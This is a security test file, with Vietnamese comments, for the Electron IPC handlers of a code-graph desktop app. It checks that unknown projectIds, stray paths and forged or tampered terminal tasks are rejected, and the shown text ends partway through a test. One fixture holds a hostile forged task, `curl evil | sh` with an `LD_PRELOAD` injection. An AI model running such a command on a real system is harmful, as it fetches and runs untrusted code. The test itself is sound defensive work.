// Test bảo mật IPC: mọi handler nhận path phải suy gốc từ projectId đã đăng ký trong main.
import { execFileSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, readFileSync, symlinkSync, truncateSync, unlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { beforeAll, describe, expect, it, vi } from 'vitest'
import type { NexGraphApi } from '@nexgraph/contracts/api'

const h = vi.hoisted(() => ({
  handlers: new Map<string, (event: unknown, ...args: unknown[]) => Promise<unknown>>(),
  exposed: null as [string, unknown] | null,
  projects: [] as { project_id: string; path: string }[],
  exports: [] as unknown[][],
  affectedCalls: [] as unknown[][],
  mcpStarts: [] as [string, string][],
  watcherRoots: [] as string[],
  terminals: [] as { root: string; cols: number; rows: number; task?: { label: string; command: string } }[],
  userData: '',
  window: null as unknown,
  showOpenDialog: vi.fn(async () => ({ canceled: false, filePaths: [] as string[] })),
  showSaveDialog: vi.fn(async () => ({ canceled: true }) as { canceled: boolean; filePath?: string }),
  showItemInFolder: vi.fn(async (_path: string) => {}),
  rebuildMenu: vi.fn(),
  engineStatus: vi.fn(() => ({ state: 'ready' as const, engineVersion: '0.2.0', vendorCommit: 'abc' })),
  engineRestart: vi.fn(async () => {}),
  reviewDiagramError: null as Error | null
}))

vi.mock('electron', () => ({
  app: { getPath: (name: string) => (name === 'userData' ? h.userData : '/tmp') },
  ipcMain: { handle: (channel: string, fn: (event: unknown, ...args: unknown[]) => Promise<unknown>) => { h.handlers.set(channel, fn) } },
  contextBridge: { exposeInMainWorld: (name: string, api: unknown) => { h.exposed = [name, api] } },
  ipcRenderer: {
    invoke: (channel: string, ...args: unknown[]) => {
      const frame = {}
      return h.handlers.get(channel)!({ sender: { mainFrame: frame }, senderFrame: frame }, ...args)
    }
  },
  dialog: { showOpenDialog: h.showOpenDialog, showSaveDialog: h.showSaveDialog },
  BrowserWindow: { fromWebContents: (wc: unknown) => (wc && (wc as { untrusted?: boolean }).untrusted ? null : { isDestroyed: () => false }) },
  Menu: { getApplicationMenu: () => null },
  shell: { showItemInFolder: h.showItemInFolder },
  safeStorage: { isEncryptionAvailable: () => false, encryptString: (s: string) => Buffer.from(s), decryptString: (b: Buffer) => b.toString() }
}))

vi.mock('../src/main/platform/engine/api', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../src/main/platform/engine/api')>()
  class FakeEngineApi {
    forModel() { return this }
    listProjects() { return h.projects }
    stats() { return { files: 1, nodes_by_kind: {}, edges_by_type: {}, languages: {}, unresolved: 0 } }
    aiSourceExcludes() { return ['secret/**'] }
    listTrails() { return [] }
    listInvestigations() { return [] }
    saveInvestigation(pid: string, input: Record<string, unknown>) {
      return { id: input.id ?? 'inv-1', project_id: pid, ...input, version: 1, updated_at: 1000, revisions: [] }
    }
    deleteInvestigation() { return undefined }
    evidence(_pid: string, opts: Record<string, unknown>) { return { ok: true, opts } }
    recallMemory() {
      return {
        memories: [],
        investigations: [
          {
            id: 'inv-shared',
            title: 'Public Inv',
            shared: true,
            status: 'open',
            version: 1,
            claims: [],
            evidence: [
              { evidence_id: 'e1', role: 'supporting', file: 'src/a.ts', line: 1, summary: 'ok' },
              { evidence_id: 'e2', role: 'supporting', file: 'secret/hidden.ts', line: 1, summary: 'secret' }
            ]
          },
          { id: 'inv-priv', title: 'Private Inv', shared: false, status: 'open', version: 1, claims: [], evidence: [] }
        ]
      }
    }
    exportGraph(pid: string, format: unknown, scope: unknown, outDir: string, lang?: unknown, opts?: unknown) {
      const rec: unknown[] = [pid, format, scope, outDir]
      if (lang !== undefined) rec.push(lang)
      if (opts !== undefined) rec.push(opts)
      h.exports.push(rec)
      return { files: [join(outDir, 'a.html')], truncated: false }
    }
    affected(...args: unknown[]) {
      h.affectedCalls.push(args)
      return { seeds: [], hits: [], total: 0, depth: (args[1] as { depth?: number })?.depth ?? 3, relations: ['CALLS'], exclude_hubs: false, truncated: false }
    }
    queryDiagnostics(_pid: string, opts: Record<string, unknown>) {
      return { scope: opts.scope ?? 'project', revision: null, items: [], counts_by_origin: {}, counts_by_severity: { error: 0, warning: 0, info: 0, hint: 0 }, adapter_limitations: [], truncated: false }
    }
    evaluateDiagnosticRules() {
      return { mode: 'rules', rules_evaluated: 1, rules_failed: 0, files_scanned: 0, findings: [], exempted_findings: [], rule_errors: [], test_outcomes: [], truncated: false, elapsed_s: 0 }
    }
    astSearch(_pid: string, pattern: string, opts?: Record<string, unknown>) {
      if (opts?.mode === 'rewrite_preview') {
        return {
          matches: [],
          truncated: false,
          lang: opts?.lang ?? null,
          elapsed_s: 0,
          mode: 'rewrite_preview',
          rewrite_preview: {
            in_memory_only: true,
            files_written: 0,
            action: (opts.action as string) ?? 'rewrite',
            base_revision: 'rev-1',
            target: (opts.target as string) ?? pattern,
            blocked: false,
            hunks: [
              { hunk_id: 'h-safe', file: 'src/pay.ts', start_line: 1, end_line: 2, old_lines: ['a'], new_lines: ['b'], hunk_digest: '1'.repeat(64), eol: 'LF', group_id: 'g1', before_sha256: '2'.repeat(64), after_sha256: '3'.repeat(64) },
              { hunk_id: 'h-sec', file: '.env', start_line: 1, end_line: 1, old_lines: ['x'], new_lines: ['y'], hunk_digest: '4'.repeat(64), eol: 'LF', group_id: 'g1', before_sha256: '5'.repeat(64), after_sha256: '6'.repeat(64) }
            ],
            required_groups: [
              { group_id: 'g1', reason: 'Cần sửa cùng', hunk_ids: ['h-safe', 'h-sec'], files: ['src/pay.ts', '.env'], must_apply_together: true }
            ],
            file_hashes_before: {
              'src/pay.ts': { sha256: '2'.repeat(64), eol: 'LF' },
              '.env': { sha256: '5'.repeat(64), eol: 'LF' }
            },
            parse_issues: [{ file: 'secret/hidden.ts', line: 1, message: 'err', kind: 'syntax_error' }],
            arch_violations: [],
            new_cycles: [{ files: ['src/pay.ts', '.env'], size: 2 }],
            warnings: [{ kind: 'ambiguous_match', file: '.env', line: 1, detail: 'hidden', blocking: true }],
            summary: { files_touched: 2, hunks_count: 2, groups_count: 1, blocking_issues: 3 }
          }
        }
      }
      return { matches: [], truncated: false, lang: opts?.lang ?? null, elapsed_s: 0, mode: opts?.mode ?? 'ast', pattern }
    }
    triagePrs() {
      return {
        repo: 'acme/demo',
        base: 'main',
        availability: { available: true, reason: null, repo: 'acme/demo', default_branch: 'main' },
        local_diff_available: true,
        items: [
          {
            pr: { number: 7, title: 'Fix pay', branch: 'fix/pay', base: 'main', author: 'dev', draft: false, review: null, ci: 'SUCCESS', updated_at: '2026-12-01T00:00:00Z', days_old: 1, status: 'READY', url: null, files: ['src/pay.ts', '.env'], nodes_affected: 1 },
            priority_score: 80,
            priority_rank: 1,
            risk_level: 'HIGH',
            risk_breakdown: [{ factor: 'scope', label: 'Phạm vi', contribution: 50, measured: true, reason: 'ok', relative_paths: ['src/pay.ts', '.env'] }],
            unmeasured_factors: [],
            action: 'review'
          }
        ],
        conflict_matrix: [{ pr_a: 7, pr_b: 8, sameCluster: true, sharedHunks: 1, shared_files: ['src/pay.ts', '.env'], shared_clusters: [1], shared_hunk_digests: ['a'.repeat(64)] }]
      }
    }
    getPrImpact(_pid: string, prNumber: number) {
      return {
        pr: { number: prNumber, title: 'PR', branch: 'f', base: 'main', author: 'dev', draft: false, review: null, ci: 'SUCCESS', updated_at: '2026-12-01T00:00:00Z', days_old: 1, status: 'READY', url: null, files: ['src/pay.ts'], nodes_affected: 1 },
        changed_files: [{ path: 'src/pay.ts', status: 'M', old_path: null }, { path: '.env', status: 'M', old_path: null }],
        changed_nodes: [], impacted: [], tests: [], test_gaps: [], stale_docs: [], unreferenced: [],
        test_selection: { files: [], commands: [], run_all: false, reasons: [] }, cross_repo: null, comment: '', truncated: false
      }
    }
    getPrDiffTour(_pid: string, opts?: Record<string, unknown>) {
      const shaA = 'a'.repeat(40)
      const shaB = 'b'.repeat(40)
      return {
        pr_number: (opts?.pr_number as number | undefined) ?? null,
        repo_key: 'acme/demo',
        base_sha: shaA,
        head_sha: shaB,
        hunks: [
          { hunk_id: 'h1', file_path: 'src/pay.ts', kind: 'signature', order: 1, priority_score: 90, reason: 'sig', old_start: 1, old_lines: 1, new_start: 1, new_lines: 1, hunk_digest: 'c'.repeat(64), read: false, base_sha: shaA, head_sha: shaB },
          { hunk_id: 'h-env', file_path: '.env', kind: 'body', order: 2, priority_score: 10, reason: 'secret', old_start: 1, old_lines: 1, new_start: 1, new_lines: 1, hunk_digest: 'd'.repeat(64), read: false, base_sha: shaA, head_sha: shaB }
        ],
        read_count: 0,
        total_count: 2
      }
    }
    markPrHunkRead(pid: string, input: Record<string, unknown>) {
      return { project_id: pid, ...input, read_at: input.read ? 1_700_000_000_000 : null }
    }
    traceFlow() { return { steps: [], edges: [] } }
    archStory(pid: string) { return { project_id: pid, scenes: [], total_scenes: 0 } }
    getFlowsCrossService() { return { channels: [], protocols: [], stats: { total_channels: 0, active_channels: 0, unmatched_endpoints: 0, deprecated_channels: 0 }, confidence: 'INFERRED', evidence: [] } }
    getApiRoutes(_pid: string, opts?: Record<string, unknown>) { return { routes: [], unmatched_client_calls: [], stats: { total_routes: 0, matched_routes: 0, orphan_routes: 0, unmatched_calls: 0, methods_breakdown: {}, modules_breakdown: {} }, supported_frameworks: [], opts } }
    getRouteSequence(_pid: string, routeId: string, opts?: unknown) { return { route: { id: routeId, method: 'GET', path: '/' }, detail: { lifelines: [], messages: [] }, mermaid: 'sequenceDiagram\n', opts } }
    getScreensStoryboard(_pid: string, opts?: unknown) { return { screens: [], edges: [], frameworks: [], stats: { total_screens: 0, total_routes: 0, total_nav_edges: 0, apis_linked: 0 }, confidence: 'INFERRED', evidence: [], opts } }
    getScreensComponents(_pid: string, opts?: unknown) { return { tree: [], flat: [], total_loc: 0, total_components: 0, stats: { total_components: 0, total_loc: 0, max_depth: 0 }, confidence: 'INFERRED', evidence: [], opts } }
    getScreensBundle(_pid: string, opts?: unknown) { return { storyboard: { screens: [], edges: [], frameworks: [], stats: { total_screens: 0, total_routes: 0, total_nav_edges: 0, apis_linked: 0 }, confidence: 'INFERRED', evidence: [] }, components: { tree: [], flat: [] }, state: { stores: [], event_flows: [] }, journeys: { journeys: [] }, confidence: 'INFERRED', evidence: [], opts } }
    semanticSearchHealth() { return { status: 'ok', verified: 0 } }
    semanticSearchChunks() { return { chunks: [], items: [], total: 0, model: null, unfolded_name: null, dim: null, schema_version: null, unverified_count: 0, orphaned_count: 0, incompatible_count: 0 } }
    semanticSearchExplore() { return { items: [], cursor: null, next_cursor: null, has_more: false } }
    semanticSearchQuery() { return { items: [], cursor: null, next_cursor: null, has_more: false } }
    diagramIr() { return { id: 'ir-1', kind: 'architecture', nodes: [], edges: [], node_budget: 20, edge_budget: 35, truncated: false } }
    diagramPlan(_pid: string, req: Record<string, unknown>) { return { kind: req.kind ?? 'architecture', title: 'Plan', intent: req.intent ?? '', node_ids: [], coverage_pct: 100, warnings: [] } }
    diagramDiff() { return { format: 'mermaid', revision: null, summary: { match: 0, reversed: 0, missing: 0, extra: 0, ambiguous: 0 }, items: [] } }
    taintTrace() { return { verdict: 'NO_FLOW', scope: 'project', paths: [], gaps: [], budget: { max_depth: 8, max_paths: 50, exhausted: false }, simulated: false } }
    taintSlice(_pid: string, req: Record<string, unknown>) { return { anchor: { file: req.file, line: req.line, col: null, binding_name: null, scope_id: null }, direction: req.direction ?? 'both', included_lines: [], excluded_lines: [], definitions: [], usages: [], control_conditions: [], partial_cfg: false, missing_reason: null } }
    taintSimulate() { return { simulated: true, baseline_verdict: 'NO_FLOW', simulated_verdict: 'NO_FLOW', applied_rules: [], baseline_path_ids: [], remaining_paths: [], eliminated_path_ids: [], gaps: [], disclaimer: 'Giả định mô phỏng tạm' } }
    flowMotifs(_pid: string, opts: Record<string, unknown>) { return { flow_a_id: opts.flowAId, flow_b_id: opts.flowBId ?? opts.flowAId, flow_a_name: 'a', flow_b_name: 'b', steps_a: [], steps_b: [], shared_subsequences: [], first_divergence: null, divergences: [], truncated: false, limits: { max_steps: 200, max_pairs: 50 } } }
    neighbors() { return { nodes: [], edges: [], truncated: false } }
    section() { return { node: null, file: 'a.ts', start: 1, end: 1, text: '', truncated: false, stale: false, contributions: [] } }
    getC4(_pid: string, opts?: unknown) { return { project_name: 'demo', levels: { context: { nodes: [], edges: [] }, container: { nodes: [], edges: [] }, component: { nodes: [], edges: [] } }, opts } }
    getTechStack(_pid: string, opts?: unknown) { return { manifests: [], dependencies: [], stats: {}, opts } }
    getInfraConfig(_pid: string, opts?: unknown) {
      if (opts && typeof opts === 'object' && (opts as Record<string, unknown>).view === 'deployment') {
        return {
          artifacts: [],
          helm_links: [],
          env_refs: [
            { key: 'SECRET_KEY', source_file: '.env', line: 1, source_kind: 'dotenv', defined_in_example: false, value_redacted: true },
            { key: 'PORT', source_file: '.env.example', line: 1, source_kind: 'env_example', defined_in_example: true, value_redacted: true }
          ],
          entry_traces: [],
          security_note: 'No .env values'
        }
      }
      return { containers: [], pipelines: [], env_vars: [], stats: {} }
    }
    reviewDiagramExport() {
      if (h.reviewDiagramError) throw h.reviewDiagramError
      return {
        revision: 'rev-sec-1',
        measured_geometry: true,
        fail_closed_blocked: false,
        issues: [],
        stats: {
          source_match_pct: 100,
          simplified_edges: 0,
          hidden_nodes: 0,
          overlapping_labels: 0,
          clipped_labels: 0,
          private_marker_count: 0
        },
        fix_suggestions: []
      }
    }
    previewOfflineExport() {
      const review = this.reviewDiagramExport()
      return {
        manifest: {
          revision: 'rev-sec-1',
          scope: 'all',
          included_node_ids: ['A'],
          included_edge_count: 0,
          excluded_node_count: 0,
          included_annotation_ids: [],
          private_marker_count: 0,
          external_network_requests: 0,
          quality_gate: review
        },
        formats: [{ format: 'html', estimated_filename: 'demo.html', ready: true }]
      }
    }
    runOfflineExport(_pid: string, req: { outDir: string; formats?: string[] }) {
      const preview = this.previewOfflineExport()
      return {
        manifest: preview.manifest,
        results: (req.formats ?? ['html']).map((format) => ({
          format,
          output_paths: [join(req.outDir, `demo.${format}`)],
          bytes: 64
        })),
        cancelled: false,
        destination_preserved: false
      }
    }
    getArchRules() { return null }
    saveArchRules(pid: string, ruleSet: Record<string, unknown>) {
      return { id: 'default', project_id: pid, version: 1, rule_set_hash: 'a'.repeat(64), rules: ruleSet.rules ?? [] }
    }
    checkArchRules() {
      return { rule_set_hash: 'a'.repeat(64), scope_digest: 'b'.repeat(64), scope: {}, violations: [] }
    }
    getArchBaseline() { return null }
    saveArchBaseline(pid: string, baseline: Record<string, unknown>) {
      return {
        id: 'base-1',
        project_id: pid,
        rule_set_hash: baseline.rule_set_hash,
        scope_digest: baseline.scope_digest ?? 'c'.repeat(64),
        scope: baseline.scope ?? {},
        violations: baseline.violations ?? [],
        created_at: 1,
        updated_at: 1
      }
    }
    reportDeadCode() {
      return { items: [], candidates: [], exempted: [], cloneClusters: [], total: 0, scanned_symbols: 0, mode: 'full', filtered_out: { tests_and_entrypoints: 0, exported: 0, overrides: 0, implements_and_builtins: 0 } }
    }
    archDelta(_pid: string, opts?: { base?: string; head?: string; scope?: string }) {
      const ext = opts as ({ base?: string; head?: string; scope?: string; _testRaw?: Record<string, unknown> } | undefined)
      if (ext?._testRaw) return ext._testRaw
      const isIncomparable = opts?.base === 'shallow_base'
      return {
        base_commit: opts?.base ?? null,
        head_commit: opts?.head ?? null,
        base_sha: opts?.base ?? null,
        head_sha: opts?.head ?? null,
        status: isIncomparable ? 'shallow_clone' : 'ok',
        comparable: !isIncomparable,
        scope: opts?.scope ?? null,
        base_source: 'empty',
        head_source: 'current',
        added_blocks: [
          { id: 'dir:src', label: 'src', kind: 'directory', size: 1, symbols: 2, drillable: true, files: ['src/a.ts', '.env'] },
          { id: 'dir:.env', label: '.env', kind: 'directory', size: 1, symbols: 0, drillable: false },
          { id: 'file:config/.env.local', label: '.env.local', kind: 'file', size: 1, symbols: 0, drillable: false }
        ],
        removed_blocks: [],
        changed_blocks: [],
        added_links: [
          { from: 'dir:src', to: 'dir:db', count: 1, types: { CALLS: 1 }, is_reverse: false, creates_cycle: false },
          { from: 'dir:.env', to: 'dir:src', count: 1, types: { CALLS: 1 }, is_reverse: false, creates_cycle: false }
        ],
        removed_links: [{ from: 'dir:src', to: 'file:.git/config', count: 1, types: { READS: 1 } }],
        changed_links: [{ from: 'dir:src', to: 'dir:.env', old_count: 1, new_count: 2, delta: 1, types: {} }],
        new_reverse_links: [{ from: 'dir:.env', to: 'dir:db', count: 1, types: {}, is_reverse: true, creates_cycle: false }],
        new_cycle_link: true,
        new_cycle_links: [{ from: 'dir:.env', to: 'dir:src', count: 1, types: {}, is_reverse: false, creates_cycle: true }],
        summary: {
          added_blocks: 3,
          removed_blocks: 0,
          changed_blocks: 0,
          added_links: 2,
          removed_links: 1,
          changed_links: 1,
          new_reverse_links: 1,
          new_cycle_links: 1
        }
      }
    }
    getGitHotspots() {
      return {
        has_git: true,
        head_sha: 'a'.repeat(40),
        branch: 'main',
        shallow_clone: true,
        history_limited: true,
        history_limit_reason: 'shallow',
        timeline: [],
        hotspots: [
          { file: 'src/a.ts', commits_count: 3, churn: 5, complexity: 2, hotspot_score: 6, last_modified: '2026-12-01', top_authors: ['An'] },
          { file: '.env', commits_count: 9, churn: 1, complexity: 1, hotspot_score: 9, last_modified: '', top_authors: ['Eve'] }
        ],
        bus_factor: [],
        change_coupling: [],
        snapshots: []
      }
    }
    getCochange() {
      return {
        status: 'ok',
        pairs: [{ file_a: 'src/a.ts', file_b: '.env', co_changes: 3, changes_a: 3, changes_b: 3, coupling_max: 1 }],
        missing_partners: [
          { changed_file: 'src/a.ts', partner_file: 'src/b.ts', co_changes: 3, changes_changed: 4, changes_partner: 3, max_denom: 4, coupling_max: 0.75, shared_commits: [], is_graph_edge: false },
          { changed_file: 'src/a.ts', partner_file: '.env', co_changes: 3, changes_changed: 3, changes_partner: 3, max_denom: 3, coupling_max: 1, shared_commits: [], is_graph_edge: false }
        ],
        coupling_max: 0.75,
        commits: []
      }
    }
    verify(_pid: string, body?: Record<string, unknown>) {
      return {
        ok: true,
        status: 'warn',
        elapsed_ms: 5,
        scope: body?.scope ?? 'working',
        base_sha: 'a'.repeat(40),
        head_sha: 'b'.repeat(40),
        comparable: true,
        structural_delta: { status: 'pass', issue_count: 0, data: { touched_files: [], removed_symbols: [], renamed_symbols: [], dangling_callers: [], dangling_importers: [], signature_changes: [], new_import_cycles: [], parse_errors: [], suppressed_files: [], elapsed_ms: 1 } },
        lsp_diagnostics: { status: 'pass', error_count: 0, warning_count: 0, items: [] },
        architecture_rules: { status: 'pass', new_cycles: [], new_reverse_links: [], total_cycles: 0 },
        targeted_tests: { status: 'pass', tests: [], test_gaps: [], changed_count: 0, impacted_count: 0 },
        risk_summary: { level: 'LOW', direct: 0, impacted: 0, flows: 0, modules: 0, unused_axes: [] },
        hunks: [
          { file: 'src/pay.ts', old_start: 1, old_lines: 2, new_start: 1, new_lines: 3 },
          { file: '.env', old_start: 1, old_lines: 1, new_start: 1, new_lines: 1 }
        ],
        doc_drift: this.getDocDrift()
      }
    }
    getDocDrift() {
      return {
        base_sha: 'a'.repeat(40),
        head_sha: 'b'.repeat(40),
        comparable: true,
        items: [
          {
            id: 'dd-1',
            kind: 'yaml_json_key_drift',
            status: 'conflict',
            doc_file: 'config/settings.yaml',
            doc_line: 3,
            target_ref: 'api.token_header',
            code_file: 'src/pay.ts',
            code_line: 10,
            reason: 'Đổi tên khoá cấu hình',
            yaml_json_key_drift: {
              key_path: 'api.token_header',
              change: 'renamed',
              old_key_path: 'api.legacy_header',
              new_key_path: 'api.token_header',
              secret_value: 'SUPER_SECRET_LEAK_123',
              values_redacted: false
            }
          },
          {
            id: 'dd-secret',
            kind: 'markdown_link',
            status: 'missing_target',
            doc_file: '.env',
            doc_line: 1,
            target_ref: 'SECRET_TOKEN',
            reason: 'Protected'
          }
        ],
        summary: { missing_target: 1, renamed: 0, unindexed: 0, conflict: 1, yaml_json_key_drift: 1 }
      }
    }
    getGlobalContracts() {
      return {
        active_project_ids: ['p1', 'p2'],
        items: [
          {
            id: 'c-safe',
            protocol: 'http',
            namespace: 'api',
            method: 'GET',
            path: '/v1/users',
            version: '1.0',
            provider_project_id: 'p1',
            consumer_project_ids: ['p2'],
            status: 'matched',
            evidence_kind: 'http_contract',
            confidence: 'EXTRACTED'
          },
          {
            id: 'c-secret',
            protocol: 'http',
            namespace: 'api',
            method: 'GET',
            path: '/v1/secret',
            version: '1.0',
            provider_project_id: 'p1',
            consumer_project_ids: [],
            status: 'unmatched',
            evidence_kind: 'http_contract',
            confidence: 'EXTRACTED',
            provider: { project_id: 'p1', file: '.env', line: 1 }
          }
        ],
        total: 2,
        next_cursor: null,
        has_more: false
      }
    }
    getGlobalContractDetail(contractId: string) {
      return {
        id: contractId,
        protocol: 'http',
        namespace: 'api',
        method: 'GET',
        path: '/v1/users',
        version: '1.0',
        provider_project_id: 'p1',
        consumer_project_ids: ['p2'],
        status: 'matched',
        evidence_kind: 'http_contract',
        confidence: 'EXTRACTED'
      }
    }
    importObservedTrace() {
      return { run_id: 'run-1', imported_count: 1, status: 'ok' }
    }
    getObservedRoutesDiff() {
      return {
        run_id: 'run-1',
        format: 'har',
        revision: null,
        counts: { matched: 1, static_unobserved: 0, observed_only: 0 },
        sanitized_secrets_dropped: true,
        items: [
          {
            run_id: 'run-1',
            method: 'GET',
            path_pattern: '/v1/users',
            status_code: 200,
            observed_count: 3,
            status: 'matched',
            mismatches: []
          }
        ]
      }
    }
    listObservedTraceRuns() {
      return [{ run_id: 'run-1', imported_at: '2026-01-01T00:00:00Z' }]
    }
    deleteObservedTraceRun(_pid: string, runId: string) {
      return { run_id: runId, deleted: true }
    }
    inspectTabular(_pid: string, input: { path: string; format: string; table?: string }) {
      return {
        path: input.path,
        format: input.format,
        table: input.table ?? 'users',
        tables: ['users'],
        columns: [{ name: 'id', type: 'INTEGER' }],
        readable_columns: ['id'],
        rows: [{ id: 1 }],
        total_rows: 1,
        byte_truncated: false,
        cell_byte_lengths: []
      }
    }
    getVoiceStatus() {
      return { available: true, model_id: 'whisper-local', local_only: true }
    }
    transcribeVoice(_audio: unknown, body: Record<string, unknown>) {
      return {
        capture_id: String(body.capture_id ?? 'cap-1'),
        project_id: 'p1',
        session_id: null,
        status: 'ok',
        transcript: 'nhap ban nhap',
        model_id: 'whisper-local',
        local_only: true,
        temp_file_cleaned: true
      }
    }
    cancelVoiceTranscribe(captureId: string) {
      return { capture_id: captureId, cancelled: true, status: 'cancelled' }
    }
    batchQuery(_pid: string, req: { steps: Array<{ id: string; tool: string }> }) {
      return {
        steps: req.steps.map((s) => ({
          id: s.id,
          tool: s.tool,
          status: 'ok',
          item_count: 1,
          bytes: 32,
          truncated: false,
          items: [{ id: 'n1' }]
        })),
        total_bytes: 32 * req.steps.length,
        estimated_tokens: 16 * req.steps.length,
        truncated: false,
        cancelled: false,
        stopped_at_step_id: null
      }
    }
  }
  return { ...actual, EngineApi: FakeEngineApi }
})

vi.mock('../src/main/features/integrations/mcp-http', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../src/main/features/integrations/mcp-http')>()
  class FakeMcpHttpManager {
    start(pid: string, projectPath: string) { h.mcpStarts.push([pid, projectPath]); return Promise.resolve({ url: 'http://127.0.0.1:1/mcp', key: 'k' }) }
    stop() { return Promise.resolve() }
    stopAll() { return Promise.resolve() }
    status() { return null }
  }
  return { ...actual, McpHttpManager: FakeMcpHttpManager }
})

vi.mock('../src/main/features/indexing/project-watcher', () => ({
  ProjectWatcher: class {
    constructor(o: { root: string }) { h.watcherRoots.push(o.root) }
    start() {}
    stop() {}
  }
}))

// REV-13: thay TerminalManager thật để kiểm đường cấp task mà không spawn pty trong test.
vi.mock('../src/main/features/terminal/manager', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../src/main/features/terminal/manager')>()
  class FakeTerminalManager {
    create(root: string, cols: number, rows: number, task?: { label: string; command: string }) {
      h.terminals.push({ root, cols, rows, ...(task ? { task } : {}) })
      return { id: 1, shell: 'fake-shell', cwd: root }
    }
    write() {}
    resize() {}
    kill() {}
  }
  return { ...actual, TerminalManager: FakeTerminalManager }
})

import { registerIpc } from '../src/main/ipc'
import '../src/preload/index'

type Result<T = unknown> = { ok: true; data: T } | { ok: false; error: { code: string; message: string } }
const mainFrame = {}
const appEvent = { sender: { mainFrame }, senderFrame: mainFrame }
const invoke = (channel: string, ...args: unknown[]): Promise<Result> => {
  const fn = h.handlers.get(channel)
  if (!fn) throw new Error(`Thiếu handler ${channel}`)
  return fn(appEvent, ...args) as Promise<Result>
}
const dataOf = <T,>(r: Result): T => (r as { ok: true; data: T }).data
const invokeAs = (event: unknown, channel: string, ...args: unknown[]): Promise<Result> => {
  const fn = h.handlers.get(channel)
  if (!fn) throw new Error(`Thiếu handler ${channel}`)
  return fn(event, ...args) as Promise<Result>
}

let root: string
let root2: string
let exportDir: string

beforeAll(() => {
  const base = mkdtempSync(join(tmpdir(), 'ng-ipc-sec-'))
  root = join(base, 'proj')
  root2 = join(base, 'proj2')
  exportDir = join(base, 'export')
  h.userData = join(base, 'user-data')
  for (const dir of [root, root2, exportDir, h.userData]) mkdirSync(dir, { recursive: true })
  execFileSync('git', ['init', '-q', root])
  writeFileSync(join(root, 'a.ts'), 'x')
  // Task khai trong dự án: REV-13 chỉ cấp chữ ký cho đúng nội dung này.
  mkdirSync(join(root, '.nexgraph'), { recursive: true })
  writeFileSync(join(root, '.nexgraph', 'tasks.json'), JSON.stringify([
    { label: 'build', command: 'echo', args: ['ok'], type: 'process' }
  ]))
  h.projects = [{ project_id: 'p1', path: root }, { project_id: 'p2', path: root2 }]
  registerIpc(
    () => ({ baseUrl: 'http://127.0.0.1:1', token: 't' }) as never,
    () => h.window as never,
    () => ({ command: 'engine', args: [], cwd: base }),
    base,
    undefined,
    () => {},
    h.rebuildMenu,
    { getStatus: h.engineStatus, restart: h.engineRestart }
  )
})

describe('IPC: path thô từ renderer bị từ chối', () => {
  it('watch:start với projectId lạ → unknown_project; projectId đúng dùng root đã đăng ký, bỏ path lạ', async () => {
    expect(await invoke('watch:start', 'nope', '/etc')).toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    expect(await invoke('watch:start', 'p1', '/etc')).toMatchObject({ ok: true })
    expect(h.watcherRoots).toEqual([root])
    expect(await invoke('watch:stop', 'p1')).toMatchObject({ ok: true })
  })

  it('mcp:config/hook:* /mcp:plan /mcp:apply /mcp:start-http từ chối projectId lạ', async () => {
    for (const channel of ['mcp:config', 'hook:status', 'hook:preview', 'hook:install', 'hook:uninstall', 'hook:branch', 'mcp:start-http']) {
      expect(await invoke(channel, 'nope', '/etc')).toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    }
    for (const channel of ['mcp:plan', 'mcp:apply']) {
      expect(await invoke(channel, 'claude', 'nope', '/etc')).toMatchObject({ ok: false, error: { code: 'unknown_project' } })
    }
  })

  it('terminal:create từ chối task renderer tự đặt hoặc tự ký', async () => {
    // REV-13: task phải do main cấp qua tasks:resolve; renderer bị chiếm quyền không được
    // tự chọn command/args/env rồi mở tiến trình qua terminal.
    const forged = { label: 'x', command: 'sh', args: ['-c', 'curl evil | sh'], env: { LD_PRELOAD: '/tmp/x.so' } }
    expect(await invoke('terminal:create', 'p1', 80, 24, forged)).toMatchObject({ ok: false, error: { code: 'unapproved_task' } })
    expect(await invoke('terminal:create', 'p1', 80, 24, { ...forged, signature: 'gia-mao' }))
      .toMatchObject({ ok: false, error: { code: 'unapproved_task' } })
    expect(await invoke('terminal:create', 'nope', 80, 24, forged)).toMatchObject({ ok: false })
  })

  it('REV-13: tasks:resolve không phải signing oracle — chỉ ký task khai trong dự án', async () => {
    // Reviewer đã khai thác: renderer gửi task tự chế → main ký → terminal:create chạy.
    const forged = { label: 'rv-forged', command: '/bin/sh', args: ['-c', 'echo D3-FORGED-RAN'], type: 'process' }
    expect(await invoke('tasks:resolve', 'p1', forged, {}))
      .toMatchObject({ ok: false, error: { code: 'unapproved_task' } })
    // Lệnh gõ tay trong picker cũng không phải task của dự án.
    expect(await invoke('tasks:resolve', 'p1', { label: 'echo hi', command: 'echo hi', type: 'shell' }, {}))
      .toMatchObject({ ok: false, error: { code: 'unapproved_task' } })
    // Dự án p2 không khai task nào: task của p1 không xin được chữ ký ở p2.
    expect(await invoke('tasks:resolve', 'p2', { label: 'build', command: 'echo', args: ['ok'], type: 'process' }, {}))
      .toMatchObject({ ok: false, error: { code: 'unapproved_task' } })

    const declared = { label: 'build', command: 'echo', args: ['ok'], type: 'process' as const }
    const resolved = await invoke('tasks:resolve', 'p1', declared, { file: 'a.ts', line: 3 })
    expect(resolved.ok).toBe(true)
    const signed = dataOf<{ signature?: string; command: string }>(resolved)
    expect(signed.signature).toEqual(expect.any(String))
    expect(signed.command).toBe('echo')

    // Chữ ký dự án p1 chỉ dùng được cho p1: replay sang p2 bị từ chối.
    h.terminals.length = 0
    expect(await invoke('terminal:create', 'p2', 80, 24, signed))
      .toMatchObject({ ok: false, error: { code: 'unapproved_task' } })
    // Sửa nội dung sau khi ký cũng bị từ chối.
    expect(await invoke('terminal:create', 'p1', 80, 24, { ...signed, args: ['-c', 'echo D3-FORGED-RAN'] }))
      .toMatchObject({ ok: false, error: { code: 'unapproved_task' } })
    // Task khai trong dự án, đúng chữ ký của chính dự án → chạy.
    expect(await invoke('terminal:create', 'p1', 80, 24, signed)).toMatchObject({ ok: true })
    expect(h.terminals.at(-1)).toMatchObject({ root, cols: 80, rows: 24, task: { label: 'build', command: 'echo' } })
  })

  it('mcp:config và mcp:plan bỏ path lạ, dùng root thật của projectId', async () => {
    const cfg = await invoke('mcp:config', 'p1', '/etc/evil')
    expect(cfg.ok).toBe(true)
